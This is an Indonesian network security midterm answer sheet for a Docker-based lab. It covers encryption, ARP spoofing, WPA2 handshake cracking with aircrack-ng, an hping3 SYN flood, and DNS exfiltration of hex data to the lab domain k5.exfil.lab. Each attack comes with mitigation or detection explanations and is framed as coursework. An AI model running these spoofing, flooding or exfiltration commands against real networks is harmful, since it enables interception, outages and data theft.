# Jawaban UTS Keamanan Jaringan

**Nama:** _______________________
**NIM:** 22552011287

## Identifikasi Kasus

- Digit NIM: 2, 2, 5, 5, 2, 0, 1, 1, 2, 8, 7
- Jumlah digit NIM = **35**
- Sisa bagi (35 mod 10) = **5**
- Nomor kasus = **Kasus 5**

**Parameter Kasus 5:**

| Item | Nilai |
|---|---|
| Container target | `target-k5` |
| Volume | `vol-k5` |
| File laporan | `laporan-k5.txt` |
| Kata sandi | `kunci-k5-2026` |
| Domain DNS | `k5.exfil.lab` |

> ⚠️ **Catatan penting sebelum submit:** Perintah di bawah ini adalah kerangka standar sesuai deskripsi tugas di soal. Sesuaikan dengan isi `02-dokumen/LEMBAR-PERINTAH-PER-KASUS.md` bagian Kasus 5 dan file/image Docker di `01-sumber-lab` yang disediakan dosen Anda, lalu ganti `<...>` dan jalankan ulang semua perintah di lab Anda sendiri untuk mengambil output asli sebagai bukti. Semua serangan dijalankan di jaringan Docker lokal (`internal: true`) — JANGAN diarahkan ke host di luar lab.

**Catatan environment host vs container:**
- **Host Docker Engine Anda berjalan di Kali Linux** — artinya tool seperti `aircrack-ng`, `hping3`, `tcpdump`, `scapy` kemungkinan sudah tersedia langsung di terminal host Anda (misalnya untuk Tugas 4 analisis handshake WPA2 yang tidak harus dijalankan di dalam container).
- **Tapi image yang dipakai tiap container** (target, attacker, korban, gateway, penyerang) **ditentukan oleh file di `01-sumber-lab`** soal Anda (Dockerfile/docker-compose yang disediakan), bukan otomatis Kali. Cek dulu image apa yang sudah disiapkan di sana sebelum menjalankan perintah — kalau image-nya minimal (alpine/debian-slim), Anda perlu install tool yang dibutuhkan di dalam container itu.
- Perintah di bawah saya tulis netral (bisa untuk Debian/Ubuntu-based image via `apt`, atau jalankan langsung di host Kali Anda jika tugas tidak mengharuskan isolasi container tertentu). Sesuaikan nama paket manager (`apt`/`apk`) sesuai image asli yang Anda pakai.

---

## Tugas 1 (Pertemuan 1): Docker, Volume, dan Compose

### 1a. Persistensi data lewat volume

```bash
# Buat volume sesuai Kasus 5
docker volume create vol-k5

# Tulis NIM ke file laporan dari container pertama
docker run --rm -v vol-k5:/data alpine sh -c "echo '22552011287' > /data/laporan-k5.txt"

# Hapus container (otomatis karena --rm), lalu baca dari container baru dengan volume yang sama
docker run --rm -v vol-k5:/data alpine cat /data/laporan-k5.txt
```

**Bukti (isi output terminal di sini):**
```
<tempel output "cat /data/laporan-k5.txt" di sini — harus menampilkan 22552011287>
```

### 1b. Docker Compose: target dan attacker

```yaml
# docker-compose.yml
version: "3.8"
services:
  target-k5:
    image: nginx:alpine
    container_name: target-k5
    networks:
      internal:
  attacker-k5:
    image: debian:bookworm-slim   # ganti sesuai image yang disediakan di 01-sumber-lab
    container_name: attacker-k5
    command: sleep infinity
    networks:
      internal:
networks:
  internal:
    internal: true
```

```bash
docker compose up -d
docker exec -it attacker-k5 bash -c "apt update && apt install -y curl && curl http://target-k5"
```

**Bukti:**
```
<tempel output curl ke halaman nginx dari attacker di sini>
```

---

## Tugas 2 (Pertemuan 2): Kriptografi

### 2a. Hash dan enkripsi AES-256

```bash
# Hash SHA-256 laporan sebelum enkripsi
sha256sum laporan-k5.txt > hash-sebelum.txt
cat hash-sebelum.txt

# Enkripsi dengan AES-256-CBC menggunakan kata sandi kasus
openssl enc -aes-256-cbc -salt -pbkdf2 \
  -in laporan-k5.txt -out laporan-k5.enc \
  -pass pass:kunci-k5-2026

# Dekripsi kembali
openssl enc -d -aes-256-cbc -pbkdf2 \
  -in laporan-k5.enc -out laporan-k5.dec \
  -pass pass:kunci-k5-2026

# Hash SHA-256 hasil dekripsi
sha256sum laporan-k5.dec > hash-sesudah.txt
cat hash-sesudah.txt
```

**Bukti (dua hash harus identik):**
```
hash-sebelum.txt: <tempel di sini>
hash-sesudah.txt : <tempel di sini>
```

### 2b. Sertifikat self-signed

```bash
openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout k5.key -out k5.crt -days 365 \
  -subj "/CN=k5.exfil.lab"

openssl x509 -in k5.crt -noout -subject -issuer
```

**Bukti:**
```
subject=CN = k5.exfil.lab
issuer=CN = k5.exfil.lab
```

**Penjelasan (2 kalimat):** Sertifikat self-signed ditandatangani oleh key-nya sendiri sehingga Subject dan Issuer sama persis, dan browser/klien tidak mempercayainya secara default karena tidak ada rantai kepercayaan ke Certificate Authority (CA) yang diakui. Sertifikat yang ditandatangani CA memiliki Issuer berbeda dari Subject (CA pihak ketiga tepercaya), sehingga identitas domain terverifikasi secara independen dan dipercaya otomatis oleh browser.

---

## Tugas 3 (Pertemuan 3): ARP Spoofing

```bash
# Topologi: korban, gateway, penyerang — image sesuai yang disediakan di 01-sumber-lab
# (pastikan container "penyerang" punya cap_add: NET_ADMIN, NET_RAW di compose agar arpspoof bisa jalan,
#  dan tool arpspoof/dsniff sudah terinstal di image tersebut — install dengan apt/apk jika belum ada)
docker compose up -d korban gateway penyerang

# Catat tabel ARP korban SEBELUM serangan
docker exec korban ip neigh show > arp-sebelum.txt
# atau: docker exec korban arp -a > arp-sebelum.txt  (jika net-tools terpasang)
cat arp-sebelum.txt

# Jalankan ARP spoofing dari container penyerang (arpspoof, bagian paket dsniff di Kali)
docker exec penyerang arpspoof -i eth0 -t <IP_korban> <IP_gateway>

# Catat tabel ARP korban SESUDAH serangan
docker exec korban ip neigh show > arp-sesudah.txt
cat arp-sesudah.txt

# Mitigasi: static ARP mengarah ke MAC gateway yang benar
docker exec korban ip neigh replace <IP_gateway> lladdr <MAC_gateway_asli> dev eth0 nud permanent
docker exec korban ip neigh show > arp-mitigasi.txt
cat arp-mitigasi.txt
```

**Bukti:**
```
arp-sebelum.txt : <MAC gateway asli>
arp-sesudah.txt : <MAC berubah menjadi MAC penyerang>
arp-mitigasi.txt: <MAC kembali ke MAC gateway asli>
```

**Penjelasan mitigasi lain selain static ARP:** Menggunakan Dynamic ARP Inspection (DAI) pada switch terkelola, yang memvalidasi setiap paket ARP terhadap tabel binding DHCP tepercaya (IP-MAC yang sah) dan menolak paket ARP palsu sebelum diteruskan ke host lain di jaringan.

---

## Tugas 4 (Pertemuan 4): Analisis Handshake WPA2

```bash
# File handshake-k5.cap dan wordlist-k5.txt disediakan penguji (letakkan di working directory container Kali)
aircrack-ng -w wordlist-k5.txt handshake-k5.cap
```

**Bukti:**
```
<tempel output aircrack-ng — "KEY FOUND! [ ... ]" ATAU "KEY NOT FOUND">
```

**Penjelasan 4 langkah WPA2 4-way handshake:**
1. **Message 1 (AP → Client):** AP mengirim ANonce (nilai acak) ke client.
2. **Message 2 (Client → AP):** Client menghasilkan SNonce, menghitung PTK (Pairwise Transient Key) dari PMK + ANonce + SNonce + MAC address, lalu mengirim SNonce beserta MIC (Message Integrity Code) ke AP.
3. **Message 3 (AP → Client):** AP menghitung PTK yang sama, memverifikasi MIC, lalu mengirim GTK (Group Temporal Key) terenkripsi beserta MIC-nya ke client.
4. **Message 4 (Client → AP):** Client mengonfirmasi penerimaan dan mengaktifkan enkripsi; setelah ini kedua pihak menggunakan PTK/GTK untuk mengenkripsi trafik data.

---

## Tugas 5 (Pertemuan 5): ICMP dengan Scapy

```python
# scapy_icmp.py
from scapy.all import IP, ICMP, sr1

pkt = IP(dst="<IP_korban>")/ICMP()
reply = sr1(pkt, timeout=3)

if reply:
    print("TTL:", reply.ttl)
    print("ICMP type:", reply.type, "(0 = Echo Reply)")
else:
    print("Tidak ada balasan")
```

```bash
# Jika dijalankan di host Kali Anda, python3-scapy biasanya sudah terpasang.
# Jika dijalankan di dalam container, pastikan scapy terinstal (pip install scapy / apt install python3-scapy).
python3 scapy_icmp.py
```

**Bukti:**
```
TTL: <nilai TTL balasan>
ICMP type: 0 (Echo Reply)
```

**Penjelasan smurf attack:** Smurf attack adalah serangan DDoS yang memanfaatkan ICMP echo request dengan alamat sumber dipalsukan (spoofed) menjadi alamat IP korban, lalu dikirim ke alamat broadcast suatu jaringan sehingga seluruh host di jaringan tersebut membalas echo reply secara bersamaan ke korban — membanjiri korban dengan trafik balasan yang jauh lebih besar dari permintaan aslinya (traffic amplification).

---

## Tugas 6 (Pertemuan 6): SYN Flood dan Three-Way Handshake

```bash
# Catat SYN_RECV sebelum serangan (ss lebih umum tersedia di Kali daripada netstat)
docker exec target-k5 ss -ant state syn-recv | wc -l

# Jalankan SYN flood selama 15 detik dari container penyerang (hping3 perlu cap_add: NET_RAW di compose)
docker exec penyerang timeout 15 hping3 -S -p 80 --flood <IP_target-k5>

# Catat SYN_RECV SAAT serangan berlangsung (jalankan di terminal lain, bersamaan)
docker exec target-k5 ss -ant state syn-recv | wc -l

# Tangkap paket saat satu koneksi HTTP normal dibuat
docker exec target-k5 tcpdump -i eth0 -c 20 'tcp port 80' -w handshake-normal.pcap &
docker exec attacker-k5 curl http://target-k5
```

**Bukti:**
```
SYN_RECV sebelum serangan : <angka kecil, misal 0>
SYN_RECV saat serangan    : <angka besar/melonjak>
tcpdump: <tempel baris SYN, SYN-ACK, ACK dari output tcpdump di sini>
```

**Penjelasan mitigasi SYN flood:** Mengaktifkan **SYN cookies** pada server (`sysctl net.ipv4.tcp_syncookies=1`), sehingga server tidak menyimpan state koneksi setengah-terbuka di memori untuk tiap SYN masuk, melainkan mengenkode informasi koneksi ke dalam nomor urut SYN-ACK yang dikirim — koneksi baru dialokasikan sumber daya hanya setelah ACK balasan yang sah diterima, sehingga penyerang tidak bisa menghabiskan tabel koneksi server.

---

## Tugas 7 (Pertemuan 7): DNS Exfiltration

```bash
# xxd, dig, nslookup biasanya sudah ada di host Kali Anda (paket dnsutils/vim-common);
# jika dijalankan di dalam container, pastikan paket tersebut terinstal di image-nya.
# Ubah NIM menjadi hex
echo -n "22552011287" | xxd -p
# contoh hasil: 3232353532303131323837

HEX=$(echo -n "22552011287" | xxd -p | tr -d '\n')

# Kirim hex sebagai subdomain ke server DNS lab
dig ${HEX}.k5.exfil.lab
# atau
nslookup ${HEX}.k5.exfil.lab
```

```bash
# Simpan log DNS di server lab, lalu jalankan skrip deteksi yang disediakan
tcpdump -i any -w dns-log-k5.pcap 'udp port 53' &
python3 deteksi_dns_exfil.py dns-log-k5.pcap
```

**Bukti:**
```
Label hex terdeteksi di log: <tempel label subdomain hex yang tercatat>
Hasil decode kembali ke NIM: 22552011287
```

Verifikasi decode manual:
```bash
echo "3232353532303131323837" | xxd -r -p
# output: 22552011287
```

**Penjelasan mengapa sulit diblokir firewall biasa:** DNS exfiltration menyalahgunakan protokol DNS (UDP port 53) yang hampir selalu diizinkan lewat firewall karena dibutuhkan untuk resolusi nama domain normal, dan data disisipkan di dalam label subdomain yang terlihat seperti query DNS biasa — firewall stateless/signature-based tidak memeriksa isi/pola payload DNS secara mendalam, sehingga sulit dibedakan dari trafik DNS sah tanpa deep packet inspection khusus.

**Satu indikator deteksi:** Panjang label subdomain yang tidak wajar (jauh lebih panjang dari nama domain normal) atau volume query DNS yang sangat tinggi ke satu domain tunggal dalam waktu singkat dari satu host — pola ini jarang terjadi pada resolusi DNS normal.

---

## Sumber Referensi

- Materi perkuliahan: https://github.com/yastiaisyah/Network-Security-Course-Bank (Pertemuan1.md – Pertemuan7.md)
- Dokumentasi resmi: `aircrack-ng`, `scapy`, `openssl`, `hping3`, `tcpdump` man pages
